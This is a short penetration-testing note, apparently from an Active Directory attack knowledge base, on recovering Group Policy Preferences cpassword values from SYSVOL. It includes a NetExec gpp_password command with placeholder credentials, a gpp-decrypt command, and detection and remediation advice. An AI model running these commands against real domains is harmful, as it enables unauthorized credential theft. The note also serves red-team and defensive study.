---
note_id: AD-3-05
title: "Group Policy Preferences credential exposure"
type: technique
phase: cred
mitre: [T1552.001]
impact_tier: standard
state_modifying: false
tools: [snaffler]
canvas_node_id: 05a05408fe17
tags: [active-directory, technique, phase/cred, mitre/T1552.001]
---

# Group Policy Preferences credential exposure

**MITRE:** `T1552.001`  |  **Phase:** `cred`  |  **Tools:** `snaffler`
> **Detection:** Review SYSVOL policy files for legacy preference password fields and correlate findings with affected account use.

---

### Affected object / attribute
**SYSVOL `Groups.xml`** (and `Services.xml`, `ScheduledTasks.xml`) — `cpassword`.

### Concept (deep)
The `cpassword` is encrypted with a **publicly known AES key** → decrypt to cleartext.

### Commands
```bash
# ── NetExec GPP password module ─────────────────────────────────────
nxc smb 10.10.10.5 -u lowpriv -p 'Password123!' -M gpp_password

# ── Manual decryption ───────────────────────────────────────────────
gpp-decrypt <cpassword>
```

### Detection
**5145** SYSVOL read of `Groups.xml`; remove `cpassword` from SYSVOL; prefer LAPS/gMSA.

---

## Connections
- **Parent MOC:** [[03 - Credential Access]]
- **Downstream / Next Steps:** [[M3 - Harvested Secrets]] *(SYSVOL pass)*
- **Tools Used:** [[Snaffler]]
- **Visual Map:** [[AD.canvas]]
